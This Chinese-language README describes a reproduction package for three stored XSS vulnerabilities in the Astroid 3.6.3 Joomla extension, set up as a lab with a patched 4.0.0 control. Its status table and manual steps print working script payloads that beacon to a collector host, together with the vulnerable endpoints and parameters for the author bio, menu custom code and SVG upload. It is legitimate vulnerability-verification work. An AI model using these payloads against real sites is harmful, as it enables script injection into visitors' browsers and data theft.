# Astroid Template Framework 3.6.3（Joomla 扩展）—— CVE-2026-154645 / 154644 / 154648 存储型 XSS 复现交付

本目录是交付根目录：一个 **Astroid Template Framework 3.6.3**（Joomla 扩展；漏洞版）与 **4.0.0**（修复对照，
同一镜像内另一个站点）的复现镜像（`role=repro`），以及三条漏洞复现三件套（PoC / PCAP / 报告）。

- **CVE-2026-154645**（CVSS 3.1 **8.4 HIGH**，CWE-79，Stored XSS）：Astroid 3.6.3 的作者框
  `framework/frontend/blog/modules/author_info.php` 把用户资料字段 `astroid_author_aboutme`（`framework/forms/author.xml`
  中该字段在 3.6.3 为 `filter="raw"`）原样 echo 进文章页 `<p class="author-description">`，并把作者名/social
  链接/图标 class 也原样输出。能编辑用户资料的后台用户（PoC 用 lab 超管 `admin`，POST
  `option=com_users&task=user.save`）可存入任意 HTML/JS，访客打开该作者撰写的文章页即执行（存储型 XSS）。
  修复于 4.0.0：字段改 `filter="safehtml"`，输出端再加 `InputFilter` + `htmlspecialchars(..., ENT_QUOTES)`。
- 同一 CVE 的同批修复（源码 diff 确认，未作为本次触发）：`Article::addMeta()` 的 `og:description`/`og:image`
  在 3.6.3 未转义、4.0.0 `htmlspecialchars`；`posttype.php` 文章类型 class 在 3.6.3 未转义、4.0.0 白名单+转义。
  详见报告 §5.1 / §7。
- **CVE-2026-154644**（CVSS 3.1 **8.4 HIGH**，CWE-79，Stored XSS through the custom code fields of menu items）：
  菜单项编辑表单（Astroid `framework/forms/custom.xml` 的 `astroid_beforehead` 等 custom code 字段，3.6.3 为
  `filter="raw"`）被 `Utility::custom()` 原样 `addCustomTag()` 进页面。**非 Super User** 但能编辑菜单项的后台账号
  （lab 账号 `menuedit` / `TplMgr#2026`，用户组 Administrator，com_menus `core.admin`）在 Home 菜单项（id=101）存
  `<script>` 后，访客首页 `<head>` 即输出并执行。修复于 4.0.0：`Client::canUseUnfilteredHtml()` + `onContentBeforeSave()`
  对无"不过滤"权限的用户丢弃所提交的 custom code（字段 readonly + 保存回滚）。
- **CVE-2026-154648**（CVSS 3.1 **8.4 HIGH**，CWE-79，Stored XSS through SVG files in the media manager）：
  Astroid 媒体管理器上传入口 `/administrator/index.php?option=com_ajax&astroid=media&action=upload&media=images`
  （`Admin::media()` + `Helper\Media::upload()`）在 3.6.3 对 `.svg` 跳过图片/MIME 校验、未用 Joomla 媒体管理器
  `MediaHelper::canUpload()` 的内容/XSS 检查，含 `<script>` 的 SVG 可上传到 `images/`；访客直接打开该 SVG URL
  （`image/svg+xml`）即执行脚本。修复于 4.0.0：`canUpload()` 拒绝（`This file type is not supported.`）、action 白名单、
  `rename()` 重校验。需要后台 `core.manage com_media` + 入口的 `core.manage com_templates`（lab 用超管 `admin`）。

交付契约与证据：

- `MANIFEST.json` —— 镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP sha256/帧数、verified_on/verified_at
- `REPORT-CVE-2026-154645.md` / `REPORT-CVE-2026-154644.md` / `REPORT-CVE-2026-154648.md` —— 逐条漏洞复现报告（结论/对照/PCAP 关键帧/边界）
- `poc/cve-2026-154645.py` / `poc/cve-2026-154644.py` / `poc/cve-2026-154648.py` —— 可独立运行的 PoC（后台 HTTP 保存
  payload；容器内 headless Chromium 访客），末行 `REPRO_VERDICT: PASS|FAIL|UNVERIFIED`
- `evidence/CVE-2026-154645.pcap` + `CVE-2026-154644.pcap` + `CVE-2026-154648.pcap` + `SHA256SUMS` + `MAP.tsv`
- `docs/CVE-2026-154645-nvd-candidates.md` —— NVD/CVE.org 扩展检索候选文档（关键词 `astroid framework`，通道 `api+cveorg`，命中 10、已选 0，候选均 `version-mismatch`，无扩展复现）
- `astroid_3.6.3_r3.tar` —— 镜像交付物（校验以 MANIFEST 的 `tar_sha256`/`tar_bytes` 为准）

同批三条（154644 / 154645 / 154648）均已复现（PASS）；同产品其它同批条目（154643/154646/154647 等）不在本轮范围。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154645 | PASS | 1422 | evidence/CVE-2026-154645.pcap | poc/cve-2026-154645.py | REPORT-CVE-2026-154645.md | admin POST user.save with jform[params][astroid_author_aboutme]=<script>window.__astroid_xss=1;new Image().src='http://172.17.0.1:38089/x?n=RV-4743e09eaea226e1abdbbbfb&f=authorbox'</script> on 3.6.3 stored the script raw (filter=raw) and the guest article page rendered <p class="author-description"><script>... (snippet '>\n      </div>\n               <p class="author-description"><script>window.__astroid_xss=1;new Image().src=\'http://172.17.0.1:38089/x?n=RV-4743e09eaea226e1abdbbbfb&f=authorbox\'</sc'); headless Chromium guest executed it (window.__astroid_xss=1) and beaconed nonce RV-4743e09eaea226e1abdbbbfb from 172.17.0.3; 4.0.0 control stored a sanitised aboutme and served no executable script, no execution, no beacon; baseline no execution |
| CVE-2026-154644 | PASS | 1511 | evidence/CVE-2026-154644.pcap | poc/cve-2026-154644.py | REPORT-CVE-2026-154644.md | non-Super-User actor menuedit (group Administrator, com_menus core.admin) POST com_menus item.save on 3.6.3 with jform[params][astroid_beforehead]=<script>window.__menu_xss=1;new Image().src="http://172.17.0.1:38090/x?n=RV-e943d7fdad2b503927961498&f=menuitem"</script> -> 'Menu item saved.'; guest front page /index.php?Itemid=101 rendered the raw script in <head> (snippet '"http://127.0.0.1:18180/index.php","name":"Home"}}]}</script>\n <!-- joomla head -->\n    <!-- head styles -->\n   <script>window.__menu_xss=1;new Image().src="http://172.17.0.1:38090/x?n=RV-e943d7fdad2b'); headless Chromium guest executed it (window.__menu_xss=1) and beaconed nonce RV-e943d7fdad2b503927961498 from 172.17.0.3; 4.0.0 control discarded the custom code for the same actor (no script in page, no execution, no beacon); baseline no execution |
| CVE-2026-154648 | PASS | 303 | evidence/CVE-2026-154648.pcap | poc/cve-2026-154648.py | REPORT-CVE-2026-154648.md | admin multipart POST /administrator/index.php?option=com_ajax&astroid=media&action=upload&media=images with file=astroidpoc-RV-31ee47ffef27554ed097e535-1797981639.svg containing <script>window.__svg_xss=1;new Image().src='http://172.17.0.1:38091/x?n=RV-31ee47ffef27554ed097e535'</script> on 3.6.3 answered '{"status":"success","code":200,"data":{"filepath":"\\/var\\/www\\/html\\/images\\/astroidpoc-RV-31ee47ffef27554ed097e535-1797981639.svg","filename":"astroidpoc-RV-31'; guest GET http://127.0.0.1:18180/images/astroidpoc-RV-31ee47ffef27554ed097e535-1797981639.svg returned HTTP 200 image/svg+xml with the raw script; headless Chromium guest executed it (window.__svg_xss=1) and beaconed nonce RV-31ee47ffef27554ed097e535 from 172.17.0.3; 4.0.0 control rejected the identical upload ('{"status":"error","code":0,"message":"This file type is not supported."}'), SVG URL stayed 404, no execution, no beacon; baseline 404 no execution |

总计 3 条：PASS=3 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准；无 .tar.sha256 伴生文件）
sha256sum astroid_3.6.3_r3.tar        # b8224aaf293b4b9d2b3141db537cfa41a430c2ba8a81faf69a9e700fed78ae0b
stat -c%s astroid_3.6.3_r3.tar        # 1796535808

# 2) 导入
docker load -i astroid_3.6.3_r3.tar
docker image inspect --format '{{.Id}}' astroid:3.6.3-r2
#   -> sha256:3bbaa79bd5615db49e4eb24306453d3fba89b3c41ccbf2603895230362096188（与 MANIFEST image.digest 一致）
```

说明：本地构建标签带部署配置的私有命名空间前缀（`<prefix>/astroid:3.6.3-r2`，前缀见部署配置的
`image_prefix`；`<prefix>` 是敏感字面量，交付物里不写全），tar 导入后按 `docker images` 取实际镜像名即可，
两者 digest 相同。

## 启动（复现环境）

```bash
docker rm -f astroid_r3_cve 2>/dev/null || true
docker run -d --name astroid_r3_cve \
  -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 \
  -p 172.17.0.1:18180:80 -p 172.17.0.1:18181:8080 \
  -p 127.0.0.1:39525:9515 \
  astroid:3.6.3-r2
# 约 10-15 秒后就绪
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18180/   # 200
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18181/   # 200
curl -sS --noproxy '*' http://127.0.0.1:39525/status | head -c 80                   # chromedriver ready
```

端口/角色：

| 宿主端口 | 容器端口 | 服务 | 说明 |
|---|---|---|---|
| `127.0.0.1:18180`、`172.17.0.1:18180` | 80 | Astroid **3.6.3**（`/var/www/html`） | 漏洞目标（Joomla 5.4.12 + `astroid_three`） |
| `127.0.0.1:18181`、`172.17.0.1:18181` | 8080 | Astroid **4.0.0**（`/var/www/html-fixed`） | 修复对照 |
| `127.0.0.1:39525` | 9515 | chromedriver | 驱动容器内 headless Chromium（PoC 扮演访客） |

`172.17.0.1` 是默认 docker bridge 网关：容器内 Chromium 经它访问宿主机发布端口上的两个站点，以及 PoC 的
collector（默认 38089），这样「浏览器 → 站点 / collector」流量经过宿主 `docker0`，可被 `dumpcap -i any` 抓到
（PoC 的 `--gateway` 默认自动读取；网关不同请显式给 `--gateway <IP>` 并相应调整 `-p` 映射与抓包 filter）。

容器内不申请任何特权（无 `--privileged` / `--cap-add` / `--network host`）；抓包在宿主机用 `dumpcap`。

**安全提示**：镜像内是实验室弱口令凭据（Joomla 超级管理员 `admin` / `JoomlaAdmin#2026`；DB 用户
`joomla` / `JoomlaLab2026`，仅 127.0.0.1），**严禁**原样暴露到公网或任何不可信网络；端口请只绑 127.0.0.1。

## 手工复现（不跑 PoC）

```bash
# 1) 以 admin 登录后台（浏览器）：http://127.0.0.1:18180/administrator/
#    Users -> Manage -> admin -> 资料页 "About Me"（jform[params][astroid_author_aboutme]）填入：
#    <script>window.__astroid_xss=1;new Image().src='http://172.17.0.1:38089/x?n=manual'</script>
#    保存（3.6.3 该字段 filter="raw"，脚本原样入库；4.0.0 同字段 filter="safehtml"，保存后标签被剥离）
# 2) 访客（未登录）打开文章页：
curl -sS --noproxy '*' 'http://127.0.0.1:18180/index.php?option=com_content&view=article&id=1&catid=2' \
  | grep -o '<p class="author-description">[^<]*<script>[^<]*</script>'
#    -> 3.6.3 原样输出 <script>…；4.0.0（18181）对应位置只剩被剥离标签后的文本

# 3) CVE-2026-154644：非超管账号 menuedit（Administrator 组，可编辑菜单项）登录后台
#    Menus -> Main Menu -> Home (id=101) -> Astroid 页签 "Before </head>"
#    （jform[params][astroid_beforehead]）填入 <script>window.__menu_xss=1</script> 并保存；
#    3.6.3 保存为原文，访客打开首页 http://127.0.0.1:18180/index.php?Itemid=101 即执行；
#    4.0.0（18181）同账号保存会被丢弃（无 "No Filtering" 权限），页面无该脚本。
#    说明：lab 的 menuedit 账号由 lab 准备阶段 SQL 克隆 tplmgr 建立（后台新建用户表单在本 lab 返回 500，
#    见 REPORT-CVE-2026-154644.md §3）；PoC 的 ensure_actor() 会幂等重建该账号。
# 4) CVE-2026-154648：admin 登录后台，通过 Astroid 媒体管理器上传含 <script> 的 .svg
#    （POST /administrator/index.php?option=com_ajax&astroid=media&action=upload&media=images&dir=images，
#     字段 file，带 Joomla CSRF token），3.6.3 返回 status=success 并写入 images/<name>.svg；
#    访客打开 http://127.0.0.1:18180/images/<name>.svg 即执行（4.0.0 返回 This file type is not supported.）。
```

## 复现验证（抓包 + nonce 绑定 + 回写 MANIFEST）

```bash
bash <kit>/scripts/repro-verify.sh poc/cve-2026-154645.py \
  --target http://127.0.0.1:18180 --cve CVE-2026-154645 --project . \
  --capture-filter "tcp port 18180 or tcp port 18181 or tcp port 38089" \
  --timeout 240 --force --update-manifest
# 末行：REPRO_VERIFY: PASS
bash <kit>/scripts/repro-verify.sh poc/cve-2026-154644.py \
  --target http://127.0.0.1:18180 --cve CVE-2026-154644 --project . \
  --capture-filter "tcp port 18180 or tcp port 18181 or tcp port 38090" \
  --timeout 240 --force --update-manifest
# 末行：REPRO_VERIFY: PASS
bash <kit>/scripts/repro-verify.sh poc/cve-2026-154648.py \
  --target http://127.0.0.1:18180 --cve CVE-2026-154648 --project . \
  --capture-filter "tcp port 18180 or tcp port 18181 or tcp port 38091" \
  --timeout 240 --force --update-manifest
# 末行：REPRO_VERIFY: PASS
```

门禁/清理：

```bash
bash <kit>/scripts/clean-delivery.sh /home/wsl/chat/astroid_3.6.3_r3   # 末行：CLEAN_DELIVERY: PASS
```
